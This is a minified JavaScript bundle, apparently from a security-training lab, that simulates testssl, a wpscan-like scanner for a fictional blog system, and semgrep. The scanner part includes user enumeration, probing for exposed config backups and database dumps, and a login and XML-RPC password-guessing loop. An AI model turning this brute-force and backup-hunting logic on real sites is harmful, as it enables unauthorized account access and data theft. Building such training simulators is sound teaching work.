 Cookie(s)                    ${I.length?`${I.length} issued: ${b?b===I.length?m(`${b}/${I.length} secure`):O(`${b}/${I.length} secure`):P("NONE secure")}, ${$?$===I.length?m(`${$}/${I.length} HttpOnly`):O(`${$}/${I.length} HttpOnly`):P("NONE HttpOnly")}`:`(none issued at "${o.target}")`}
 Security headers             ${w.length?w.map((A,j)=>`${j?" ".repeat(30):""}${m(A.replace(/(^|-)(\w)/g,(D,ue,re)=>ue+re.toUpperCase()))}: ${c(A).slice(0,80)}`).join(`
`):P("--")}
 Reverse Proxy banner         ${c("via")??"--"}

`),y("HSTS",v&&E>=15552e3?"OK":"LOW",v??"not offered"),y("banner_server","INFO",c("server")??"none"),y("cookie_secure",b===I.length?"INFO":"MEDIUM",`${b}/${I.length}`)}if(X("vulnerable")){let c=Q.ok&&/gzip|br|deflate/i.test(Q.headers.get("content-encoding")??"");S(`${h.b} Testing vulnerabilities ${h.r}

 POODLE, SSL (CVE-2014-3566)               ${m("not vulnerable (OK)")}, no SSLv3 support
 BEAST (CVE-2011-3389)                     ${Y["1.0"]?`${O("VULNERABLE")} -- but also supports higher protocols  TLSv1.1 TLSv1.2 (likely mitigated)`:`${m("not vulnerable (OK)")}, no SSL3 or TLS1`}
 BREACH (CVE-2013-3587)                    ${c?`${O('potentially NOT ok, "gzip" HTTP compression detected.')} - only supplied "${o.target}" tested
                                           Can be ignored for static pages or if no secrets in the page`:`${m("no gzip/deflate/compress/br HTTP compression (OK)")}  - only supplied "${o.target}" tested`}
 Heartbleed, CCS, ROBOT, FREAK, DROWN...   not simulated here, they need the real protocol

`),y("BEAST",Y["1.0"]?"LOW":"OK",Y["1.0"]?"TLS 1.0 offered":"no SSL3 or TLS1"),y("BREACH",c?"MEDIUM":"OK",c?"gzip HTTP compression detected":"no compression")}return S(` Done ${Ze("%Y-%m-%d %H:%M:%S",e.sh.now())} -->> ${i}:${o.port} (${o.hostname}) <<--

`),t.logfile&&Ie(e,t.logfile,p),t.jsonfile&&Ie(e,t.jsonfile,JSON.stringify(q,null,4)+`
`),t.csvfile&&Ie(e,t.csvfile,['"id","fqdn/ip","port","severity","finding","cve","cwe"',...q.map(c=>[c.id,c.ip,c.port,c.severity,c.finding,"",""].map(v=>`"${String(v).replace(/"/g,"'")}"`).join(","))].join(`
`)+`
`),e.sh.note("testssl",o.hostname),0}var Fa="akin-guard backup-buddy cache-master classic-editor contact-seven cookie-note custom-fields easy-forms event-calendar file-manager form-dock gallery-pro image-slider import-export jet-tools login-lock mail-poet map-pin media-library newsletter page-builder photo-gallery popup-maker query-monitor redirect-helper restaurant-menu seo-pack shop-front simple-history site-map social-share spam-shield statistics table-press ticket-desk translate-it user-roles video-embed visitor-count webform wiki-pages woo-shop".split(" "),_a="papertrail twentyfive harbour minimal starter magazine storefront".split(" ");async function gi(e){let{o:t}=lt(e.args,{"h|help":"bool",hh:"bool",version:"bool",url:"str","e|enumerate":"str?","U|usernames":"str","P|passwords":"str","password-attack":"str","plugins-detection":"str","detection-mode":"str",stealthy:"bool","random-user-agent":"bool","user-agent":"str",proxy:"str","cookie-string":"str","http-auth":"str","disable-tls-checks":"bool","o|output":"str","f|format":"str","t|max-threads":"int",throttle:"int",force:"bool","no-banner":"bool","no-update":"bool",update:"bool","api-token":"str",headers:"str","request-timeout":"int"},{on:(c,v)=>new ye(`
Scan Aborted: ${c==="value"?`The option ${v} needs a value`:`invalid option: ${v}`}
`,1)});if(t.version)return e.out(`qpscan 3.8 (works like wpscan 3.8)
`),0;if(t.help||t.hh||!e.args.length)return e.out(`Usage: qpscan [options]

qpscan reads sites that run Quillpress, the fictional blog system of this course. It works like wpscan,
the tool for WordPress: the options have the same names.

        --url URL                      The URL of the blog to scan. This option is mandatory
    -h, --help                         Display the simple help and exit
        --version                      Display the version and exit
    -e, --enumerate [OPTS]             Enumeration Process. Default: vp,vt,u
                                        p   Popular plugins      ap  All plugins      vp  Vulnerable plugins
                                        t   Popular themes       at  All themes       vt  Vulnerable themes
                                        cb  Config backups       dbe Db exports       u   User IDs range, e.g: u1-5
    -P, --passwords FILE-PATH          List of passwords to use during the password attack.
    -U, --usernames LIST               List of usernames, or a file
        --password-attack ATTACK       qp-login (default) or xmlrpc
        --plugins-detection MODE       passive (default), aggressive, mixed
        --stealthy                     Alias for --random-user-agent --detection-mode passive
        --random-user-agent            Use a random user-agent for each scan
        --http-auth login:password
        --cookie-string COOKIE
        --proxy protocol://IP:port
        --disable-tls-checks           Disables SSL/TLS certificate verification
    -o, --output FILE                  Output to FILE
    -t, --max-threads VALUE            The max threads to use (default 5)
        --force                        Do not check if the target is running Quillpress

`),0;t.enumerate&&t.enumerate.startsWith("-")&&(t.enumerate=void 0);let s=c=>(e.out(`
Scan Aborted: ${c}
`),4);if(!t.url)return s("One of the following options is required: --url, --update, --help, --hh, --version");let n=(/^https?:\/\//.test(t.url)?t.url:"http://"+t.url).replace(/\/?$/,"/");if(!Oe(n))return s(`The URL ${t.url} is not valid`);let o="",u=c=>{o+=c+`
`,t.output||e.out(c+`
`)},i=[];t["cookie-string"]&&i.push(["Cookie",t["cookie-string"]]),t["http-auth"]&&i.push(["Authorization","Basic "+it(ze(t["http-auth"]))]);let h=new Ye(e,{via:"qpscan",ua:t["user-agent"]??(t["random-user-agent"]||t.stealthy?"Mozilla/5.0 (X11; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0":"QPScan v3.8.25 (https://qpscan.example/)"),proxy:t.proxy,insecure:!!t["disable-tls-checks"],timeout:t["request-timeout"]??60,threads:t["max-threads"]??5,delay:t.throttle??0,extra:i}),q=t.stealthy||t["detection-mode"]==="passive",p=c=>h.send({url:Ve(n,c)}),S=e.sh.now(),m=await p("");if(!m.ok)return s(m.error.code==="cert"?`The url supplied '${n}' seems to be down (SSL peer certificate or SSH remote key was not OK)`:`The url supplied '${n}' seems to be down (${m.error.code==="dns"?"Couldn't resolve host name":m.error.code==="refused"?"Couldn't connect to server":"Timeout was reached"})`);if(m.status>=300&&m.status<400&&Oe(Ve(n,m.headers.get("location")))?.host!==Oe(n).host)return s(`The URL supplied redirects to ${Ve(n,m.headers.get("location"))}. Use the --ignore-main-redirect option to ignore the redirection and scan the target, or change the --url option value to the redirected URL.`);if(m.status===401)return s("HTTP authentication required (or was invalid), please provide it with --http-auth");if(m.status===403)return s("The target is responding with a 403, this might be due to a WAF. Please re-try with --random-user-agent");let O=/\/qp-(content|includes|json)\//.test(m.text)||/content="Quillpress/.test(m.text);if(!O&&!q){let c=await p("qp-login.php");O=c.ok&&c.status===200&&/Quillpress|loginform/.test(c.text)}if(!O&&!t.force)return s("The remote website is up, but does not seem to be running Quillpress.");t["no-banner"]||u(`${"_".repeat(63)}

         qpscan 3.8, the reader for Quillpress sites
         It works like wpscan does for WordPress
${"_".repeat(63)}
`);let y=c=>Ze("%a %b %e %H:%M:%S %Y",c);u(`[+] URL: ${n} [${m.ip}]
[+] Started: ${y(S)}

Interesting Finding(s):
`);let C=["server","x-powered-by"].filter(c=>m.headers.get(c));C.length&&u(`[+] Headers
 | Interesting ${C.length>1?"Entries":"Entry"}:${C.length>1?`
`+C.map(c=>` |  - ${c==="server"?"Server":"X-Powered-By"}: ${m.headers.get(c)}`).join(`
`):` ${C[0]==="server"?"Server":"X-Powered-By"}: ${m.headers.get(C[0])}`}
 | Found By: Headers (Passive Detection)
 | Confidence: 100%
`);let N=async(c,v,E,I="",b=100)=>{if(q)return null;let $=await p(c);return $.ok&&v($)?($.keep(),u(`[+] ${E}: ${Ve(n,c)}
${typeof I=="function"?I($):I} | Found By: Direct Access (Aggressive Detection)
 | Confidence: ${b}%
`),$):null};if(!q){let c=await p("robots.txt");if(c.ok&&c.status===200&&/disallow|allow/i.test(c.text)){let v=[...c.text.matchAll(/^\s*(?:dis)?allow\s*:\s*(\S+)/gim)].map(E=>E[1]);u(`[+] robots.txt found: ${n}robots.txt
${v.length?` | Interesting Entries:
${v.map(E=>` |  - ${E}`).join(`
`)}
`:""} | Found By: Robots Txt (Aggressive Detection)
 | Confidence: 100%
`)}}let Z=!1;if(!q){let c=await h.send({method:"POST",url:Ve(n,"xmlrpc.php"),body:'<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>',headers:[["Content-Type","text/xml"]]});Z=c.ok&&c.status===200&&/<methodResponse>|XML-RPC/i.test(c.text),Z&&(c.keep(),u(`[+] XML-RPC seems to be enabled: ${n}xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - It answers sign-ins too, so a limit on the login page alone is not enough
`))}let _=null,x=[],U=await N("readme.html",c=>c.status===200&&/Quillpress/.test(c.text),"Quillpress readme found");await N("qp-content/uploads/",c=>c.status===200&&/<title>Index of/.test(c.text),"Upload directory has listing enabled"),await N("qp-content/debug.log",c=>c.status===200&&/PHP|\[\d\d-/.test(c.text),"Debug Log found"),await N("qp-cron.php",c=>c.status===200,"The external QP-Cron seems to be enabled","",60);let X=/<meta name="generator" content="Quillpress ([\d.]+)/.exec(m.text);if(X&&x.push([X[1],"Meta Generator (Passive Detection)",`${n}, Match: 'Quillpress ${X[1]}'`]),!q){let c=await p("feed/"),v=c.ok&&/<generator>([^<]*?v=([\d.]+)[^<]*)<\/generator>/.exec(c.text);v&&x.push([v[2],"Rss Generator (Aggressive Detection)",`${n}feed/, <generator>${v[1]}</generator>`])}if(U){let c=/[Vv]ersion\s+([\d.]+)/.exec(U.text);c&&x.push([c[1],"Readme (Aggressive Detection)",`${n}readme.html, Match: 'Version ${c[1]}'`])}x.length?(_=x[0][0],u(`[+] Quillpress version ${_} identified.
 | Found By: ${x[0][1]}
 |  - ${x[0][2]}
${x[1]?` | Confirmed By: ${x[1][1]}
 |  - ${x[1][2]}
`:""}`)):u(`[i] The Quillpress version could not be detected.
`);let Y=m.text,H=/\/qp-content\/themes\/([\w-]+)\/style\.css(?:\?ver=([\d.]+))?/.exec(Y);if(H){let c=Ve(n,`/qp-content/themes/${H[1]}/style.css`),v=await h.send({url:c}),E=v.ok&&/Theme Name:\s*(.+)/i.exec(v.text)?.[1],I=v.ok&&/Version:\s*([\d.]+)/i.exec(v.text)?.[1]||H[2];u(`[+] Quillpress theme in use: ${H[1]}
 | Location: ${n}qp-content/themes/${H[1]}/
 | Style URL: ${c}${H[2]?"?ver="+H[2]:""}
${E?` | Style Name: ${E.trim()}
`:""} |
 | Found By: Css Style In Homepage (Passive Detection)
 |
 | Version: ${I??"unknown"} (80% confidence)
`)}let F=t.enumerate??(e.args.some(c=>/^(-e|--enumerate)/.test(c))||!t.passwords?"vp,vt,u":""),V=F.split(",").map(c=>c.trim()),ne=async c=>{for(let E of["readme.txt","README.txt"]){let I=await p(`qp-content/plugins/${c}/${E}`),b=I.ok&&I.status===200&&/Stable tag:\s*([\d.]+)/i.exec(I.text);if(b)return[b[1],`Readme - Stable Tag (Aggressive Detection)
 |  - ${n}qp-content/plugins/${c}/${E}`]}let v=new RegExp(`/qp-content/plugins/${c}/[^"']*\\?ver=([\\d.]+)`).exec(Y);return v?[v[1],`Query Parameter (Passive Detection)
 |  - ${n}, Match: 'ver=${v[1]}'`]:null};if(V.some(c=>/^(p|ap|vp)$/.test(c))||!F){let c=t["plugins-detection"]??"passive",v=new Map;for(let E of Y.matchAll(/\/qp-content\/plugins\/([\w-]+)\//g))v.set(E[1],"Urls In Homepage (Passive Detection)");if(c!=="passive"&&!q){let E=await p(`qp-content/plugins/${ut(n).str(9)}/`);for(let I of[...new Set([...Fa,...$n.filter(b=>/^[a-z-]+$/.test(b)).slice(0,V.includes("ap")?200:0)])]){let b=await p(`qp-content/plugins/${I}/`);b.ok&&!v.has(I)&&(b.status===200||b.status===403||b.status===401)&&b.status!==E.status&&(b.keep(),v.set(I,"Known Locations (Aggressive Detection)"));let $=v.has(I)?null:await p(`qp-content/plugins/${I}/readme.txt`);$?.ok&&$.status===200&&/===|Stable tag/i.test($.text)&&($.keep(),v.set(I,"Known Locations (Aggressive Detection)"))}}if(u(`[+] Enumerating ${V.includes("ap")?"All":V.includes("p")?"Most Popular":"Vulnerable"} Plugins (via ${c==="passive"?"Passive":"Aggressive"} Methods)`),v.size){u(`
[i] Plugin(s) Identified:
`);for(let[E,I]of v){let b=q?null:await ne(E);u(`[+] ${E}
 | Location: ${n}qp-content/plugins/${E}/
 |
 | Found By: ${I}
 |
 | ${b?`Version: ${b[0]} (100% confidence)
 | Found By: ${b[1]}`:"The version could not be determined."}
`)}u(`[i] No list of weaknesses is built in. Compare the versions with the change logs and advisories of each plugin.
`)}else u(`
[i] No plugins Found.
`);e.sh.note("qpscan.plugins",[...v.keys()].join())}if(V.some(c=>/^(t|at)$/.test(c))){let c=[];for(let v of _a){let E=await p(`qp-content/themes/${v}/style.css`);E.ok&&E.status===200&&c.push(v)}u(`[+] Enumerating Themes (via Aggressive Methods)

${c.length?`[i] Theme(s) Identified:

`+c.map(v=>`[+] ${v}
 | Location: ${n}qp-content/themes/${v}/
`).join(`
`):`[i] No themes Found.
`}`)}if(V.includes("cb")){u(`[+] Enumerating Config Backups (via Passive and Aggressive Methods)
`);let c=[];for(let v of["qp-config.php.bak","qp-config.php~","qp-config.php.old","qp-config.php.save","qp-config.php.swp","qp-config.txt","qp-config.bak",".qp-config.php.swp","qp-config.php_bak","qp-config.old"]){let E=await p(v);E.ok&&E.status===200&&/define\s*\(|DB_PASSWORD/i.test(E.text)&&(E.keep(),c.push(v))}u(c.length?`[i] Config Backup(s) Identified:

${c.map(v=>`[!] ${n}${v}
 | Found By: Direct Access (Aggressive Detection)
`).join(`
`)}`:`[i] No Config Backups Found.
`)}if(V.includes("dbe")){u(`[+] Enumerating DB Exports (via Passive and Aggressive Methods)
`);let c=[];for(let v of["backup.sql","db.sql","database.sql","dump.sql","quillpress.sql","qp.sql","mysql.sql","site.sql","backup.sql.gz"]){let E=await p(v);E.ok&&E.status===200&&!/<html/i.test(E.text)&&(E.keep(),c.push(v))}u(c.length?`[i] Db Export(s) Identified:

${c.map(v=>`[!] ${n}${v}
 | Found By: Direct Access (Aggressive Detection)
`).join(`
`)}`:`[i] No DB Exports Found.
`)}let J=new Map,ce=V.find(c=>/^u(\d+(-\d+)?)?$/.test(c))??(t.passwords&&!t.usernames?"u":null);if(ce){let c=/(\d+)(?:-(\d+))?/.exec(ce),v=c?+c[1]:1,E=c?+(c[2]??c[1]):10,I=(b,$)=>{J.has(b)||J.set(b,[]),J.get(b).includes($)||J.get(b).push($)};for(let b of Y.matchAll(/\/author\/([\w.-]+)\//g))I(b[1],"Author Posts - Author Pattern (Passive Detection)");if(!q){let b=await p("qp-json/qp/v2/users");if(b.ok&&b.status===200)try{for(let $ of JSON.parse(b.text))$.slug&&I($.slug,`Qp Json Api (Aggressive Detection)
 |  - ${n}qp-json/qp/v2/users`);b.keep()}catch{}for(let $=v;$<=Math.min(E,v+100);$++){let w=await p(`?author=${$}`),A=w.ok&&w.headers.get("location"),j=/\/author\/([\w.-]+)\/?/.exec(A||(w.ok&&w.status===200?/<body class="[^"]*author[^"]*author-([\w.-]+)/.exec(w.text)?.[0]??"":""));j&&(w.keep(),I(j[1],"Author Id Brute Forcing - Author Pattern (Aggressive Detection)"))}}if(u(`[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <=========> (${E-v+1} / ${E-v+1}) 100.00% Time: 00:00:00
`),J.size){u(`[i] User(s) Identified:
`);for(let[b,$]of J)u(`[+] ${b}
 | Found By: ${$[0]}
${$.length>1?` | Confirmed By:
${$.slice(1).map(w=>` |  ${w}`).join(`
`)}
`:""}`)}else u(`[i] No Users Found.
`);e.sh.note("qpscan.users",[...J.keys()].join())}if(t.passwords){let c=xe(e,t.passwords);if(c===null)return s(`The file ${t.passwords} does not exist or is not readable`);let v=Pe(c).filter(Boolean),E=[...J.keys()];if(t.usernames&&(E=e.vfs.tryGet(e.abs(t.usernames))?.t==="f"?Pe(xe(e,t.usernames)).filter(Boolean):t.usernames.split(",").map(b=>b.trim())),!E.length)u(`[i] No user to test, name one with -U
`);else{let I=t["password-attack"]==="xmlrpc"?"Xmlrpc":"Qp Login";if(I==="Xmlrpc"&&!Z)return s("The XML-RPC interface is not enabled, please use --password-attack qp-login");u(`[+] Performing password attack on ${I} against ${E.length} user/s`);let b=new Pt(e,e.out),$=[],w=0,A=j=>j.replace(/[<>&]/g,D=>`&#${D.charCodeAt(0)};`);try{for(let j of v){for(let D of E.filter(ue=>!$.some(re=>re[0]===ue))){w++;let ue;if(I==="Xmlrpc"){let re=await h.send({method:"POST",url:Ve(n,"xmlrpc.php"),headers:[["Content-Type","text/xml"]],body:`<?xml version="1.0"?><methodCall><methodName>qp.getUsersBlogs</methodName><params><param><value><string>${A(D)}</string></value></param><param><value><string>${A(j)}</string></value></param></params></methodCall>`});ue=re.ok&&re.status===200&&!/faultCode/.test(re.text)&&/methodResponse/.test(re.text)?re:null}else{let re=await h.send({method:"POST",url:Ve(n,"qp-login.php"),body:`log=${encodeURIComponent(D)}&pwd=${encodeURIComponent(j)}&qp-submit=Log+In`,headers:[["Content-Type","application/x-www-form-urlencoded"],["Cookie","quillpress_test_cookie=QP%20Cookie%20check"]]});ue=re.ok&&re.status===302?re:null}b.show(` Trying ${D} / ${j} Time: 00:00:${Ot(Math.floor(h.elapsed/1e3)%60)} (${w} / ${v.length*E.length}) ${(100*w/(v.length*E.length)).toFixed(2)}%`),ue&&(ue.keep(),b.clear(),$.push([D,j]),u(`[SUCCESS] - ${D} / ${j}`))}if($.length===E.length)break}}catch(j){throw b.clear(),j instanceof ht&&e.out(`
Scan Aborted: Canceled by User
`),j}b.clear(),u($.length?`
[!] Valid Combinations Found:
${$.map(([j,D])=>` | Username: ${j}, Password: ${D}`).join(`
`)}
`:`
[i] No Valid Passwords Found.
`),e.sh.note("qpscan.password",$.map(j=>j.join(":")).join())}}let Q=Math.max(1,Math.round((e.sh.now()-S)/1e3));return u(`[+] Finished: ${y(e.sh.now())}
[+] Requests Done: ${h.n}
[+] Elapsed time: ${Ot(Math.floor(Q/3600))}:${Ot(Math.floor(Q/60)%60)}:${Ot(Q%60)}`),t.output&&Ie(e,t.output,o),0}var $i="1.190.0",Cn="/usr/share/semgrep-rules",Wa=Object.fromEntries(Object.keys(He).map(e=>[e,""])),ls=(e,t)=>`${e} ${t}${e===1?"":"s"}`,rn=e=>Array.isArray(e)?e:e==null?[]:[e],wi={ERROR:3,HIGH:3,CRITICAL:3,WARNING:2,MEDIUM:2,INFO:1,LOW:1,INVENTORY:1,EXPERIMENT:1},Ba=/(^|\/)(node_modules|build|dist|vendor|\.env|\.venv|\.tox|\.npm|\.yarn|test|tests|\.git|\.semgrep)(\/|$)|\.min\.js$|_test\.go$/,an=e=>{let t=e.replace(/^\.\//,"").replace(/\/$/,""),s=new RegExp("^"+t.replace(/[.+^${}()|[\]\\]/g,"\\$&").replace(/\*\*\/?/g,"\0").replace(/\*/g,"[^/]*").replace(/\?/g,"[^/]").replace(/\0/g,"(?:.*/)?")+"(?:/.*)?$");return n=>t.includes("/")?s.test(n):n.split("/").some((o,u,i)=>s.test(i.slice(u).join("/")))},Ga=(e,t)=>e.split(`
`).flatMap(s=>{let n=[],o="";for(let u of s.split(" "))o&&o.length+1+u.length>t?(n.push(o),o=u):o=o?o+" "+u:u;return n.push(o),n}),za=`Usage: semgrep scan [OPTIONS] [TARGETS]...

  Searches TARGET paths for matches to rules or patterns. Defaults to searching
  the entire current working directory.

  To get started: semgrep scan --config ${Cn}/python.yaml .

Options:
  -c, -f, --config TEXT      YAML file, or folder with YAML files, of rules
  -e, --pattern TEXT         Code search pattern. Needs --lang
  -l, --lang TEXT            python, javascript, typescript, java, csharp, php, go,
                             or regex for rules with pattern-regex
  --exclude TEXT             Skip any file or folder whose path matches
  --include TEXT             Only look at files whose path matches
  --severity [INFO|WARNING|ERROR]
  --json                     Output results in Semgrep's JSON format
  -o, --output TEXT          Save the results to a file
  -a, --autofix              Apply the fixes of the rules (key "fix")
  --dryrun                   With --autofix: only show them
  --error                    Exit 1 if there are any findings
  --validate                 Check the rules, do not search
  --max-lines-per-finding N  Default 10, 0 for all
  --no-git-ignore            Do not skip the files that Git ignores
  -q, --quiet                Only output findings
  -v, --verbose              Show more details
  --version

Not simulated here: the registry (p/..., r/..., auto), login, ci, JSX, mode join and
extract, typed metavariables. Rules written for this lab are in ${Cn}.
`;async function bi(e){let t=[...e.args];if(t[0]==="scan")t.shift();else if(["ci","login","logout","lsp","mcp","publish","test","show","install-semgrep-pro"].includes(t[0]))throw new ye(`semgrep: ${t[0]} is not simulated here`,2);let{o:s,rest:n}=lt(t,{"c|f|config":"many","e|pattern":"str","l|lang":"str",exclude:"many",include:"many",severity:"many",json:"bool",text:"bool","o|output":"str","a|autofix":"bool",dryrun:"bool",error:"bool",validate:"bool","max-lines-per-finding":"int","no-git-ignore":"bool","use-git-ignore":"bool","q|quiet":"bool","v|verbose":"bool",debug:"bool",version:"bool","h|help":"bool",metrics:"str","disable-version-check":"bool","enable-version-check":"bool","j|jobs":"int",timeout:"int",strict:"bool","no-rewrite-rule-ids":"bool","rewrite-rule-ids":"bool","disable-nosem":"bool","enable-nosem":"bool",sarif:"bool","gitlab-sast":"bool","junit-xml":"bool",emacs:"bool",vim:"bool",test:"bool","dataflow-traces":"bool","force-color":"bool","max-target-bytes":"str",replacement:"str",pro:"bool","baseline-commit":"str"},{on:(r,l)=>new ye(r==="value"?`semgrep scan: option '${l}' needs an argument`:`Usage: semgrep scan [OPTIONS] [TARGETS]...
Try 'semgrep scan -h' for help.

Error: No such option: ${l}`,2)});for(let r of["sarif","gitlab-sast","junit-xml","emacs","vim","test","dataflow-traces","replacement","pro","baseline-commit"])if(s[r])throw new ye(`semgrep: --${r} is not simulated here`,2);if(s.version)return e.out($i+`
`),0;if(s.help)return e.out(za),0;let o=e.tty&&!s.output?He:Wa,u=r=>{s.quiet||e.err(r)},i=r=>`${" ".repeat(r.length+4)}
${" ".repeat(r.length+4)}
┌${"─".repeat(r.length+2)}┐
│ ${r} │
└${"─".repeat(r.length+2)}┘
`,h=r=>e.err(`[${o.bred}ERROR${o.r}] ${r}
`),q=e.abs("."),p=r=>r===q?".":r.startsWith(q+"/")?r.slice(q.length+1):r,S=[],m=0,P=[],O=(r,l,f,g)=>{let z=l.split(`
`),W=Math.max(0,z.findIndex(k=>new RegExp(`^\\s*(- )?id:\\s*["']?${String(f??"").replace(/[^\w-]/g,".")}["']?\\s*$`).test(k))),le=W+1;for(;le<z.length&&!/^\s*- id:/.test(z[le])&&z[le].trim();)le++;let ve=Math.min(le,W+12);return`semgrep error: Invalid rule schema
  --> ${r}:${W+1}
${z.slice(W,ve).map((k,ee)=>`${W+ee+1} | ${k}`).join(`
`)}

${g}
`},y=(r,l)=>{let f=xe(e,r)??"",g;try{g=Cs(f)}catch(W){m++,h(`Invalid YAML file ${l}:
	${W.message}${W.line&&!/line \d/.test(W.message)?`
	  in "<file>", line ${W.line}`:""}`);return}if(!g||!Array.isArray(g.rules)){m++,h(`${l} is missing 'rules' as top-level key, or it is not a list`);return}let z=p(r).split("/").slice(0,-1).filter(W=>W&&W!==".").join(".");for(let W of g.rules){let le=null;if(!W||typeof W!="object"){m++,e.err(O(l,f,"","a rule must be an object with id, message, languages, severity and a pattern"));continue}for(let k of["id","languages","message","severity"])if(W[k]===void 0||W[k]===null){le=`One of these properties is missing: '${k}'`;break}!le&&!["pattern","patterns","pattern-either","pattern-regex","pattern-sources","mode"].some(k=>k in W)&&(le="One of these properties is missing: 'pattern', 'patterns', 'pattern-either', 'pattern-regex', 'pattern-sources'"),!le&&wi[String(W.severity)]===void 0&&(le=`'${W.severity}' is not one of ['ERROR', 'WARNING', 'INFO', 'INVENTORY', 'EXPERIMENT', 'CRITICAL', 'HIGH', 'MEDIUM', 'LOW']`);let ve=rn(W.languages).map(k=>zn[String(k).toLowerCase()]);if(!le&&ve.includes(void 0)&&(le=`invalid language ${rn(W.languages)[ve.indexOf(void 0)]}. This lab knows python, javascript, typescript, java, csharp, php, go and regex`),le){m++,P.push(le),e.err(O(l,f,W.id,le));continue}try{S.push({id:s["no-rewrite-rule-ids"]||!z?String(W.id):`${z}.${W.id}`,r:W,L:[...new Set(ve)],C:Vn(W,[...new Set(ve)])})}catch(k){if(!(k instanceof Jn))throw k;k.kind==="schema"?(m++,P.push(k.message),e.err(O(l,f,W.id,k.message))):(P.push(k.message),S.push({id:String(W.id),r:W,L:[...new Set(ve)],fail:k}))}}},C=rn(s.config);if(s.pattern!==void 0){if(!s.lang)return h("-e/--pattern and -l/--lang must both be specified"),2;let r=zn[s.lang.toLowerCase()];if(!r||r==="regex"||r==="generic")return h(`unsupported language: ${s.lang}. Supported here: python, javascript, typescript, java, csharp, php, go`),2;let l={id:"-",pattern:s.pattern,message:s.pattern,languages:[s.lang],severity:"ERROR"};try{S.push({id:"-",anon:!0,r:l,L:[r],C:Vn(l,[r])})}catch(f){if(!(f instanceof Jn))throw f;S.push({id:"-",r:l,L:[r],fail:f})}}else if(!C.length)return h(`No config given and the registry is not simulated here. Try: semgrep --config ${Cn} .`),2;for(let r of C){if(/^(auto|[pr]\/.*|https?:.*|supply-chain|policy)$/.test(r))return h(`the registry is not simulated here (${r}). Rules for this lab are in ${Cn}`),7;let l=e.abs(r),f=e.vfs.tryGet(l,{who:e.who});if(!f)return h(`WARNING: unable to find a config; path \`${r}\` does not exist`),h("invalid configuration file found (1 configs were invalid)"),7;if(f.t==="d"){let g=(z,W)=>{for(let le of[...e.vfs.tryGet(z)?.c?.keys()??[]].sort())e.vfs.tryGet(`${z}/${le}`)?.t==="d"?g(`${z}/${le}`,`${W}/${le}`):/\.ya?ml$/.test(le)&&y(`${z}/${le}`,`${W}/${le}`)};g(l,r.replace(/\/$/,""))}else y(l,r)}let N=S.filter(r=>r.fail),Z=r=>{let l=r.fail;h(`Rule parse error in rule ${r.id}:
 ${l.kind==="pattern"?`Invalid pattern for ${or[l.lang]??l.lang}: ${l.message}
----- pattern -----
${l.pattern}
----- end pattern -----`:l.message}`)};if(s.validate){let r=m+N.length;return e.err(r?`Configuration is invalid - found ${r} configuration error(s), and ${S.length-N.length} rule(s).
`:`Configuration is valid - found 0 configuration error(s), and ${S.length} rule(s).
`),N.forEach(Z),e.sh.note("semgrep.validate",r?"bad":"ok"),r?2:0}if(m)return h(`invalid configuration file found (${m} configs were invalid)`),7;let _=S;if(s.severity){let r=s.severity.map(l=>l.toUpperCase());_=S.filter(l=>r.includes(String(l.r.severity)))}let x=n.length?n:["."],U=[],X=(s.include??[]).map(an),Y=(s.exclude??[]).map(an),H=[],F={inc:[],exc:[]},V=xe(e,".semgrepignore"),ne=V===null?r=>Ba.test(r):(()=>{let r=V.split(`
`).map(l=>l.trim()).filter(l=>l&&l[0]!=="#"&&l[0]!==":").map(an);return l=>/(^|\/)\.git(\/|$)/.test(l)||r.some(f=>f(l))})(),J=r=>{let l=r;for(;l;){if(e.vfs.tryGet(l+"/.git/HEAD"))return l;l=l.slice(0,l.lastIndexOf("/"))}return null},ce=s["no-git-ignore"]?null:J(q),Q=null;if(ce)try{Q=new fr(new bs({vfs:e.vfs,who:e.who,gd:ce+"/.git",wt:ce}))}catch{Q=null}let c=r=>{let l=e.vfs.tryGet(r,{who:e.who});return l?.t==="d"?[...l.c.keys()].flatMap(f=>c(`${r}/${f}`)):l?[r]:[]},v=new Set,E=(r,l,f)=>{let g=e.vfs.tryGet(r,{who:e.who});if(!g||v.has(r))return;let z=p(r);if(!f&&ne(z)){/(^|\/)\.git$/.test(z)||H.push(...c(r).map(p));return}if(!(!f&&Q&&Q.one?.(r.slice(ce.length+1),g.t==="d")&&!Q.one(r.slice(ce.length+1),g.t==="d").neg)){if(Y.some(W=>W(z))){F.exc.push(...c(r).map(p));return}if(g.t==="d"){for(let W of[...g.c.keys()].sort())E(r==="/"?"/"+W:`${r}/${W}`,l==="."?W:`${l}/${W}`);return}if(!(g.t!=="f"||g.bin||(g.data?.length??0)>1e6)){if(X.length&&!X.some(W=>W(z))){F.inc.push(z);return}v.add(r),U.push({p:r,sh:l,given:f})}}};for(let r of x){let l=e.abs(r);if(!e.vfs.exists(l))return h(`Invalid scanning root: ${r}`),2;E(l,r.replace(/\/$/,"")||"/",e.vfs.tryGet(l)?.t==="f")}let I=[...new Set(_.flatMap(r=>r.L))];u(i("Scan Status")+`  Scanning ${ls(U.length,"file")}${ce?" tracked by git":""} with ${ls(_.length,"Code rule")}:
`);let b=[],$=_.filter(r=>!r.fail),w=new Set,A=0,j=0,D=I.map(r=>[r,_.filter(l=>l.L.includes(r)).length,U.filter(l=>Xn[r].test(l.p)||l.given&&I.length===1).length]).filter(r=>r[2]),ue={javascript:"js",typescript:"ts",regex:"<multilang>"};if(!D.length)u(`  Nothing to scan.
`);else if(s.pattern!==void 0||_.length===1)u(`  Scanning ${ls(D[0][2],"file")}.
`);else if(D.length===1)u(`  Scanning ${ls(D[0][2],"file")} with ${ls(D[0][1],`${ue[D[0][0]]??D[0][0]} rule`)}.
`);else{let r=Math.max(8,...D.map(g=>(ue[g[0]]??g[0]).length)),l="  ",f=["Custom       "+_.length];u(`
${l}${"Language".padEnd(r)}   Rules   Files          Origin   Rules
 ${"─".repeat(r+18)}        ${"─".repeat(16)}
${D.map((g,z)=>`${l}${(ue[g[0]]??g[0]).padEnd(r)}   ${String(g[1]).padStart(5)}   ${String(g[2]).padStart(5)}${z?"":`          ${f[0]}`}
`).join("")}
